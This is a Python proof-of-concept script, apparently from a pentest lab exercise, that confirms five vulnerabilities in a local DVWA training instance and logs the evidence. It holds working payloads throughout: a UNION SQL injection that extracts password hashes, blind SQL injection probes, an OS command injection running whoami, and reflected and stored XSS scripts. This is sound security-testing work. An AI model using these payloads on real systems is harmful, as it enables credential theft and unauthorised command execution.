# Підтвердження 5 вразливостей DVWA (локальний стенд, Етап 3). Доказ → poc/evidence.json.
import json
import re
import sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent.parent / "security_tests"))
import dvwa_client as c  # noqa: E402

evidence = []


def record(vid, name, cwe, payload, proof, ok):
    status = "ПІДТВЕРДЖЕНО" if ok else "НЕ ВІДТВОРЕНО"
    evidence.append({"id": vid, "name": name, "cwe": cwe, "payload": payload,
                     "proof": proof, "confirmed": ok})
    print(f"[{status}] {vid} {name} ({cwe})")
    print(f"    payload: {payload}")
    print(f"    proof  : {proof}\n")


def pre(html_text):
    # Беремо лише вміст <pre>…</pre>: у виводі ping є 'time<1ms', що ламає наївне стрипання тегів.
    blocks = re.findall(r"<pre>(.*?)</pre>", html_text, re.S)
    return [b.replace("<br />", "\n").replace("<br>", "\n") for b in blocks]


def main():
    c.reset_database()
    s = c.login("low")

    # 1. SQL Injection (CWE-89)
    payload = "' UNION SELECT user, password FROM users -- -"
    r = s.get(c.BASE_URL + "/vulnerabilities/sqli/", params={"id": payload, "Submit": "Submit"})
    hashes = re.findall(r"Surname:\s*([0-9a-f]{32})", "\n".join(pre(r.text)))
    record("SQLI", "SQL Injection (UNION)", "CWE-89",
           "id=" + payload,
           f"Витягнуто {len(hashes)} MD5-хешів паролів, напр. admin→{hashes[0] if hashes else '-'}",
           len(hashes) >= 5)

    # 2. Blind SQL Injection (CWE-89)
    r_true = s.get(c.BASE_URL + "/vulnerabilities/sqli_blind/",
                   params={"id": "1' AND '1'='1", "Submit": "Submit"})
    r_false = s.get(c.BASE_URL + "/vulnerabilities/sqli_blind/",
                    params={"id": "1' AND '1'='2", "Submit": "Submit"})
    t_exists = "exists in the database" in r_true.text
    f_missing = "MISSING from the database" in r_false.text
    record("SQLI_BLIND", "Blind SQL Injection (boolean-based)", "CWE-89",
           "id=1' AND '1'='1  vs  id=1' AND '1'='2",
           f"TRUE→'exists' ({r_true.status_code}), FALSE→'MISSING' ({r_false.status_code}): "
           "булева відмінність підтверджує сліпу ін'єкцію",
           t_exists and f_missing)

    # 3. Command Injection (CWE-78)
    payload = "127.0.0.1 & whoami"
    r = s.post(c.BASE_URL + "/vulnerabilities/exec/", data={"ip": payload, "Submit": "Submit"})
    out = "\n".join(pre(r.text))
    ping_done = "Ping statistics" in out or "ping statistics" in out.lower()
    user_line = [l.strip() for l in out.splitlines()
                 if "\\" in l and "Reply" not in l and "statistics" not in l
                 and "Packet" not in l and l.strip()]
    record("CMDI", "OS Command Injection", "CWE-78",
           "ip=" + payload,
           f"Після виводу ping виконано whoami → {(user_line[:1] or ['(порожньо)'])[0]}",
           bool(user_line) and ping_done)

    # 4. Reflected XSS (CWE-79)
    payload = "<script>alert(document.cookie)</script>"
    r = s.get(c.BASE_URL + "/vulnerabilities/xss_r/", params={"name": payload})
    reflected = payload in r.text
    record("XSS_R", "Reflected XSS", "CWE-79",
           "name=" + payload,
           "Рядок <script>…</script> повернуто у HTML дослівно (без htmlspecialchars)",
           reflected)

    # 5. Stored XSS (CWE-79)
    payload = "<script>alert('stored-xss')</script>"
    r0 = s.get(c.BASE_URL + "/vulnerabilities/xss_s/")
    tok = c._token(r0.text) if "user_token" in r0.text else ""
    s.post(c.BASE_URL + "/vulnerabilities/xss_s/",
           data={"txtName": "pentester", "mtxMessage": payload,
                 "btnSign": "Sign Guestbook", "user_token": tok})
    r = s.get(c.BASE_URL + "/vulnerabilities/xss_s/")
    stored = payload in r.text
    s2 = c.login("low")
    r2 = s2.get(c.BASE_URL + "/vulnerabilities/xss_s/")
    record("XSS_S", "Stored XSS (guestbook)", "CWE-79",
           "mtxMessage=" + payload,
           "Скрипт збережено в БД і повернуто в HTML як поточній, так і новій сесії",
           stored and payload in r2.text)

    Path(__file__).with_name("evidence.json").write_text(
        json.dumps(evidence, ensure_ascii=False, indent=2), encoding="utf-8")
    confirmed = sum(e["confirmed"] for e in evidence)
    print(f"Підтверджено {confirmed} з {len(evidence)} вразливостей.")
    return 0 if confirmed >= 5 else 1


if __name__ == "__main__":
    sys.exit(main())
